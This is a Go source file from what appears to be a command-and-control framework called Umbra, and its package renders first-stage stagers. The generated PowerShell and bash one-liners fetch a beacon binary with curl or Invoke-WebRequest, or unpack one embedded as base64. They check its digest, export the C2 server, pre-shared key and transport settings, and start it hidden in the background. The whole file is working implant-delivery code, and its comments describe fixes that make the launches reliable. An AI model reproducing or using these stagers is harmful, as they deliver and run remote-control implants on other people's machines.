// Package stager builds the small first-stage loaders.
//
// A stager is the classic "stage 0": a one-liner that fetches the beacon and
// runs it, so the operator never has to push a binary by hand. It carries the
// pre-shared key, which is why it must be treated as a secret: anybody who
// reads the stager can impersonate that implant.
//
// The generated one-liners are deliberately boring and reviewable: they use
// the platform's own downloader, verify the SHA-256 of the payload when one
// is known, and pass the configuration through environment variables so the
// beacon's own configuration rules still apply.
//
// Four shapes are rendered:
//
//   - the download stager fetches the beacon from a url the operator names;
//   - the store stager fetches it from the file store of the server itself,
//     so the operator does not need a third party host to serve it;
//   - the offline stager carries the beacon inside itself, for the host that
//     has no way out;
//   - the shim is the digest check on its own: it downloads the payload,
//     proves it and hands the path to the real stager.
//
// One stager is rendered per transport, and the environment it exports is the
// one the implant expects for that transport.
package stager

import (
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"strings"
)

// Platform names.
const (
	PlatformWindows = "windows"
	PlatformLinux   = "linux"
	PlatformMacOS   = "macos"
)

// Transport names. Every transport of the framework has a stager.
const (
	TransportTCP  = "tcp"
	TransportHTTP = "http"
	TransportWS   = "ws"
	TransportDNS  = "dns"
	TransportSMTP = "smtp"
	TransportS3   = "s3"
	TransportDoh  = "doh"
)

// The shapes of a stager.
const (
	// ModeDownload fetches the payload from a url.
	ModeDownload = "download"
	// ModeStore fetches the payload from the file store of the server.
	ModeStore = "store"
	// ModeOffline carries the payload inside the stager.
	ModeOffline = "offline"
	// ModeShim downloads the payload and proves its digest.
	ModeShim = "shim"
)

// The route the file store of the server is served on.
const StoreRoute = "/api/v1/artifact/"

// Errors the operator sees.
var (
	ErrUnsupportedPlatform  = errors.New("stager: unsupported platform")
	ErrUnsupportedTransport = errors.New("stager: unsupported transport")
	ErrNoPayload            = errors.New("stager: the stager needs a payload")
	ErrNoDigest             = errors.New("stager: the shim needs the digest of the payload")
)

// Options describes the implant a stager should fetch and run.
type Options struct {
	// Platform is windows, linux or macos.
	Platform string
	// Transport is tcp, http, ws, dns, smtp, s3 or doh.
	Transport string
	// Server is the C2 address (host:port for tcp, host for http/dns).
	Server string
	// HTTPPath is the beacon route for the http transport.
	HTTPPath string
	// WSPath is the route of the WebSocket upgrade.
	WSPath string
	// DohURL is the DNS-over-HTTPS resolver endpoint of the doh
	// transport ("https://host/dns-query").
	DohURL string
	// HTTPProfile is the traffic profile of the http transport, the name
	// the beacon resolves at its first connection.
	HTTPProfile string
	// HTTPHostHeader is the fronting Host of the http transport.
	HTTPHostHeader string
	// DNSResolver is the resolver that answers for the tunnel domain.
	DNSResolver string
	// DNSDomain is the domain the tunnel answers for.
	DNSDomain string
	// SMTPAddr and POP3Addr are the addresses of the mail transport.
	SMTPAddr string
	POP3Addr string
	// S3Endpoint is the address of the object store.
	S3Endpoint string
	// S3Region is the region of the buckets of the object store.
	S3Region string
	// S3TasksBucket and S3ResultsBucket are the buckets of the object store.
	S3TasksBucket   string
	S3ResultsBucket string
	// URL is the download location of the beacon binary. It may be empty for
	// the tcp transport, where the beacon is deployed by other means.
	URL string
	// SHA256 is the expected digest of the downloaded payload (hex).
	SHA256 string
	// PSK is the agent pre-shared key (raw bytes).
	PSK []byte
	// AgentID is the identity the beacon reports.
	AgentID string
	// Sleep and Jitter are the initial beacon cadence.
	Sleep  int
	Jitter int
	// Mode is the shape of the stager: download, store, offline or shim.
	Mode string
	// Payload is the beacon binary for the offline stager.
	Payload []byte
	// StoreName is the name of the beacon inside the file store of the
	// server.
	StoreName string
	// StoreBase is the base url of the server that holds the store
	// ("http://10.0.0.5:8080"). The stager builds the url of the artifact
	// from it.
	StoreBase string
}

// shQuote wraps a value for a POSIX shell.
//
// A single quoted string cannot contain a single quote, so the one character
// that matters is closed, escaped and reopened: `it's` becomes `'it'\”s'`.
// Every value the operator can put in a stager -- the server, the paths, the
// agent id -- goes through here.  Without it a quote in a server address ends
// the string and the rest of the value is a command, which is a shell
// injection in a script that is pasted into a shell on somebody else's host.
func shQuote(value string) string {
	return "'" + strings.ReplaceAll(value, "'", `'\''`) + "'"
}

// psQuote wraps a value for PowerShell.
//
// PowerShell escapes a single quote inside a single quoted string by doubling
// it.  The values are the same ones: a url or an agent id with a quote in it
// otherwise ends the string early and the script does not parse.
func psQuote(value string) string {
	return "'" + strings.ReplaceAll(value, "'", "''") + "'"
}

// Validate checks the options and fills in the defaults.
func (o *Options) Validate() error {
	switch o.Platform {
	case PlatformWindows, PlatformLinux, PlatformMacOS:
	case "":
		return errors.New("stager: a platform is required")
	default:
		return fmt.Errorf("%w: %q", ErrUnsupportedPlatform, o.Platform)
	}
	switch o.Transport {
	case TransportTCP, TransportHTTP, TransportWS, TransportDNS, TransportSMTP, TransportS3, TransportDoh:
	case "":
		o.Transport = TransportTCP
	default:
		return fmt.Errorf("%w: %q", ErrUnsupportedTransport, o.Transport)
	}
	switch o.Mode {
	case ModeDownload, ModeStore, ModeOffline, ModeShim:
	case "":
		o.Mode = ModeDownload
	default:
		return fmt.Errorf("stager: unsupported mode %q", o.Mode)
	}
	if o.Server == "" {
		return errors.New("stager: a server address is required")
	}
	if o.Transport == TransportDoh && o.DohURL == "" {
		return errors.New("stager: the doh transport needs the resolver url")
	}
	if o.HTTPPath == "" {
		o.HTTPPath = "/api/v1/beacon"
	}
	if o.WSPath == "" {
		o.WSPath = "/api/v1/beacon"
	}
	if o.Sleep <= 0 {
		o.Sleep = 5
	}
	// Jitter is a percentage between 0 and 90, which is the rule the
	// configuration enforces as well.  The old test was `Jitter < 0`, which
	// turned a negative jitter into 20 -- the least likely thing the
	// operator meant -- and let 1000 through.
	if o.Jitter < 0 || o.Jitter > 90 {
		o.Jitter = 20
	}
	switch o.Mode {
	case ModeOffline:
		if len(o.Payload) == 0 {
			return fmt.Errorf("%w: the offline stager carries the beacon", ErrNoPayload)
		}
	case ModeShim:
		// The shim is the digest check: without a digest there is nothing
		// to prove.
		if o.SHA256 == "" {
			return fmt.Errorf("%w: %s", ErrNoDigest, "sha256")
		}
	}
	return nil
}

// PayloadURL is the address the stager downloads the beacon from.
//
// The download stager uses the url the operator named. The store stager
// uses the file store of the server: the operator drops the beacon into the
// store once and the stager pulls it from there.
func (o Options) PayloadURL() (string, error) {
	if err := o.Validate(); err != nil {
		return "", err
	}
	switch o.Mode {
	case ModeStore:
		return o.storeURL()
	case ModeDownload, ModeShim:
		if o.URL == "" {
			return "", errors.New("stager: the stager needs a download url")
		}
		return o.URL, nil
	case ModeOffline:
		return "", fmt.Errorf("%w: the offline stager carries the beacon", ErrNoPayload)
	}
	return "", errors.New("stager: unknown mode")
}

// storeURL is the address of the beacon inside the file store of the
// server.
func (o Options) storeURL() (string, error) {
	if o.StoreName == "" {
		return "", errors.New("stager: the store stager needs the name of the artifact")
	}
	if o.StoreBase == "" {
		return "", errors.New("stager: the store stager needs the address of the server")
	}
	base := strings.TrimSuffix(o.StoreBase, "/")
	if !strings.HasPrefix(base, "http://") && !strings.HasPrefix(base, "https://") {
		base = "http://" + base
	}
	return base + StoreRoute + o.StoreName, nil
}

// env renders the environment the beacon expects.
//
// Every transport gets the variables it needs: the address of the server for
// the ones that dial it, the route for the ones that use a path, the domain
// for the tunnel and the buckets for the object store.
func (o Options) env() []string {
	out := []string{
		"UMBRA_SERVER=" + o.Server,
		"UMBRA_TRANSPORT=" + o.Transport,
		"UMBRA_PSK=" + hex.EncodeToString(o.PSK),
		"UMBRA_SLEEP=" + fmt.Sprintf("%d", o.Sleep),
		"UMBRA_JITTER=" + fmt.Sprintf("%d", o.Jitter),
	}
	if o.Transport == TransportHTTP {
		out = append(out, "UMBRA_HTTP_PATH="+o.HTTPPath)
		if o.HTTPProfile != "" {
			out = append(out, "UMBRA_HTTP_PROFILE="+o.HTTPProfile)
		}
		if o.HTTPHostHeader != "" {
			out = append(out, "UMBRA_HTTP_HOST_HEADER="+o.HTTPHostHeader)
		}
	}
	if o.Transport == TransportDoh {
		out = append(out, "UMBRA_DOH_URL="+o.DohURL)
		if o.DNSDomain != "" {
			out = append(out, "UMBRA_DNS_DOMAIN="+o.DNSDomain)
		}
	}
	if o.Transport == TransportWS {
		out = append(out, "UMBRA_WS_PATH="+o.WSPath)
	}
	if o.Transport == TransportDNS {
		if o.DNSResolver != "" {
			out = append(out, "UMBRA_DNS_RESOLVER="+o.DNSResolver)
		}
		if o.DNSDomain != "" {
			out = append(out, "UMBRA_DNS_DOMAIN="+o.DNSDomain)
		}
	}
	if o.Transport == TransportSMTP {
		if o.SMTPAddr != "" {
			out = append(out, "UMBRA_SMTP_ADDR="+o.SMTPAddr)
		}
		if o.POP3Addr != "" {
			out = append(out, "UMBRA_POP3_ADDR="+o.POP3Addr)
		}
	}
	if o.Transport == TransportS3 {
		if o.S3Endpoint != "" {
			out = append(out, "UMBRA_S3_ENDPOINT="+o.S3Endpoint)
		}
		if o.S3Region != "" {
			out = append(out, "UMBRA_S3_REGION="+o.S3Region)
		}
		if o.S3TasksBucket != "" {
			out = append(out, "UMBRA_S3_TASKS_BUCKET="+o.S3TasksBucket)
		}
		if o.S3ResultsBucket != "" {
			out = append(out, "UMBRA_S3_RESULTS_BUCKET="+o.S3ResultsBucket)
		}
	}
	if o.AgentID != "" {
		out = append(out, "UMBRA_AGENT_ID="+o.AgentID)
	}
	return out
}

// PowerShell renders a Windows stager.
func PowerShell(o Options) (string, error) {
	if err := o.Validate(); err != nil {
		return "", err
	}
	if o.Platform != PlatformWindows {
		return "", fmt.Errorf("%w: powershell stagers are for windows", ErrUnsupportedPlatform)
	}
	if o.Mode == ModeOffline {
		return powershellOffline(o)
	}
	url, err := o.PayloadURL()
	if err != nil {
		return "", err
	}
	return powershellCommon(o, fmt.Sprintf("$u=%s;$t=[IO.Path]::GetTempFileName();Invoke-WebRequest -Uri $u -OutFile $t;", psQuote(url)))
}

// powershellCommon renders the part every Windows stager shares: the digest
// check, the environment, and the start.
//
// Two rules are the whole point of this function.
//
// The beacon is started with no arguments.  The old script passed
// '-server','$env:UMBRA_SERVER': both in single quotes, which PowerShell does
// not expand, so the beacon was handed the literal text `$env:UMBRA_SERVER`;
// and `-server` is not a flag the Rust beacon accepts at all -- it takes
// `--server`/`-s` and refuses anything else with "unknown argument", which
// means the beacon exited before it dialed anything.  The Go beacon reads its
// server from UMBRA_SERVER in the first place.  So: the environment is the
// interface, and the script exports it.
//
// Every value is quoted with psQuote, because a quote in a url or an agent id
// otherwise ends the string early and the script does not parse.
func powershellCommon(o Options, prefix string) (string, error) {
	var b strings.Builder
	b.WriteString("$ErrorActionPreference='Stop';")
	b.WriteString(prefix)
	if o.SHA256 != "" {
		b.WriteString(fmt.Sprintf("$h=%s;", psQuote(strings.ToLower(o.SHA256))))
		b.WriteString("if((Get-FileHash -Algorithm SHA256 $t).Hash.ToLower() -ne $h){Remove-Item $t;throw 'umbra: digest mismatch'};")
	}
	b.WriteString(psEnv(o))
	b.WriteString("Start-Process -FilePath $t -WindowStyle Hidden;")
	b.WriteString("Remove-Item $t -ErrorAction SilentlyContinue;")
	return b.String(), nil
}

// psEnv renders the environment of the beacon as PowerShell assignments.  The
// values are quoted like every other value in the script.
func psEnv(o Options) string {
	var b strings.Builder
	for _, e := range o.env() {
		name, value, ok := strings.Cut(e, "=")
		if !ok {
			continue
		}
		b.WriteString(fmt.Sprintf("$env:%s=%s;", name, psQuote(value)))
	}
	return b.String()
}

// powershellOffline renders the stager that carries the beacon inside
// itself: the host has no way out, so the payload travels with the script.
func powershellOffline(o Options) (string, error) {
	encoded := base64.StdEncoding.EncodeToString(o.Payload)
	prefix := fmt.Sprintf("$b=%s;$t=[IO.Path]::GetTempFileName();[IO.File]::WriteAllBytes($t,[Convert]::FromBase64String($b));", psQuote(encoded))
	return powershellCommon(o, prefix)
}

// Bash renders a POSIX stager (Linux and macOS).
func Bash(o Options) (string, error) {
	if err := o.Validate(); err != nil {
		return "", err
	}
	if o.Platform == PlatformWindows {
		return "", fmt.Errorf("%w: bash stagers are not for windows", ErrUnsupportedPlatform)
	}
	if o.Mode == ModeOffline {
		return bashOffline(o)
	}
	url, err := o.PayloadURL()
	if err != nil {
		return "", err
	}
	var b strings.Builder
	b.WriteString("set -e;")
	b.WriteString(fmt.Sprintf("u=%s;", shQuote(url)))
	b.WriteString("t=$(mktemp);")
	b.WriteString("curl -fsSL \"$u\" -o \"$t\";")
	b.WriteString(digestCheck(o))
	b.WriteString("chmod +x \"$t\";")
	b.WriteString(shEnv(o))
	b.WriteString(shLaunch())
	return b.String(), nil
}

// shLaunch starts the payload in the background.
//
// It does *not* remove the file, and that is the fix for a real fault.  The
// old script ran `"$t" &` and `rm -f "$t"` on the next statement: the shell
// reads a script as it executes it, so the removal could land before the shell
// had read past the line that launched it, and then the shell itself failed --
// the payload had not even been exec'd.  A loop of ten rendered scripts
// started six of them.
//
// Waiting for the removal to fail does not work either: on Linux `rm` succeeds
// while a script is running, because the running image is read through the
// inode the shell keeps open, and the failure comes later, in the shell.  So
// the file is left in place.  It is a temporary file in the system temp
// directory, and it holds the beacon the host is running anyway; a beacon that
// never started is the worse outcome, and a stager that deletes a file it
// cannot safely delete is a stager that works most of the time.
func shLaunch() string {
	return "\"$t\" >/dev/null 2>&1 &"
}

// shEnv renders the environment of the beacon as POSIX assignments.
//
// The values are the operator's, and one of them is a key: they are quoted one
// by one rather than pasted, because a quote in a value is a command in the
// script otherwise.
func shEnv(o Options) string {
	var b strings.Builder
	for _, e := range o.env() {
		name, value, ok := strings.Cut(e, "=")
		if !ok {
			continue
		}
		b.WriteString(fmt.Sprintf("%s=%s;export %s;", name, shQuote(value), name))
	}
	return b.String()
}

// digestCheck renders the digest check of the POSIX stager.
//
// The check has to work on the platform it is rendered for.  macOS does not
// have `sha256sum` -- that is GNU coreutils -- and what it ships is
// `shasum -a 256`; on macOS the old check therefore failed with "command not
// found", and under `set -e` that is the end of the stager.
//
// The path is passed to the tool as an argument and not as a line of a check
// file, which is what the old form did: it wrote `"$t"` inside a single quoted
// string, where the shell does not expand it, so sha256sum was asked to read a
// file literally named `"$t"`.  That is why no digest was ever verified.
func digestCheck(o Options) string {
	if o.SHA256 == "" {
		return ""
	}
	digest := shQuote(strings.ToLower(o.SHA256))
	path := shQuoteForDoubleQuote()
	if o.Platform == PlatformMacOS {
		return fmt.Sprintf(
			"h=$(shasum -a 256 \"%s\" | cut -d' ' -f1);"+
				"if [ \"$h\" != %s ]; then rm -f \"%s\"; exit 1; fi;",
			path, digest, path)
	}
	return fmt.Sprintf(
		"h=$(sha256sum \"%s\" | cut -d' ' -f1);"+
			"if [ \"$h\" != %s ]; then rm -f \"%s\"; exit 1; fi;",
		path, digest, path)
}

// shQuoteForDoubleQuote is the variable that holds the path, written inside a
// double quoted string: `"$t"` is right, and the old code put the quotes
// inside the value instead of around it.
//
// It exists as a name so the two checks above read as one rule rather than as
// two pieces of string arithmetic.
func shQuoteForDoubleQuote() string { return "$t" }

// bashOffline renders the stager that carries the beacon inside itself.
func bashOffline(o Options) (string, error) {
	encoded := base64.StdEncoding.EncodeToString(o.Payload)
	var b strings.Builder
	b.WriteString("set -e;")
	b.WriteString(fmt.Sprintf("b='%s';", encoded))
	b.WriteString("t=$(mktemp);")
	b.WriteString("printf '%s' \"$b\" | base64 -d > \"$t\";")
	b.WriteString(digestCheck(o))
	b.WriteString("chmod +x \"$t\";")
	b.WriteString(shEnv(o))
	b.WriteString(shLaunch())
	return b.String(), nil
}

// Shim renders the digest check on its own.
//
// The shim downloads the payload, proves that it is the one the operator
// signed off on, and then runs it. It is the part of the stager an
// operator can hand to somebody else: the check stands on its own.
func Shim(o Options) (string, error) {
	if err := o.Validate(); err != nil {
		return "", err
	}
	if o.SHA256 == "" {
		return "", fmt.Errorf("%w: %s", ErrNoDigest, "sha256")
	}
	if o.URL == "" {
		return "", errors.New("stager: the shim needs a download url")
	}
	if o.Platform == PlatformWindows {
		var b strings.Builder
		b.WriteString("$ErrorActionPreference='Stop';")
		b.WriteString(fmt.Sprintf("$u=%s;", psQuote(o.URL)))
		b.WriteString(fmt.Sprintf("$h=%s;", psQuote(strings.ToLower(o.SHA256))))
		b.WriteString("$t=[IO.Path]::GetTempFileName();")
		b.WriteString("Invoke-WebRequest -Uri $u -OutFile $t;")
		b.WriteString("if((Get-FileHash -Algorithm SHA256 $t).Hash.ToLower() -ne $h){Remove-Item $t;throw 'umbra: digest mismatch'};")
		b.WriteString("Write-Output $t;")
		return b.String(), nil
	}
	var b strings.Builder
	b.WriteString("set -e;")
	b.WriteString(fmt.Sprintf("u=%s;", shQuote(o.URL)))
	b.WriteString("t=$(mktemp);")
	b.WriteString("curl -fsSL \"$u\" -o \"$t\";")
	b.WriteString(digestCheck(o))
	b.WriteString("chmod +x \"$t\";")
	b.WriteString("printf '%s' \"$t\";")
	return b.String(), nil
}

// Render returns the stager for the requested platform.
//
// The mode decides the shape: the download stager, the stager that pulls
// the beacon from the file store of the server, the stager that carries
// the beacon inside itself, and the shim that only proves the digest.
func Render(o Options) (string, error) {
	if o.Mode == ModeShim {
		return Shim(o)
	}
	switch o.Platform {
	case PlatformWindows:
		return PowerShell(o)
	case PlatformLinux, PlatformMacOS:
		return Bash(o)
	default:
		return "", fmt.Errorf("%w: %q", ErrUnsupportedPlatform, o.Platform)
	}
}
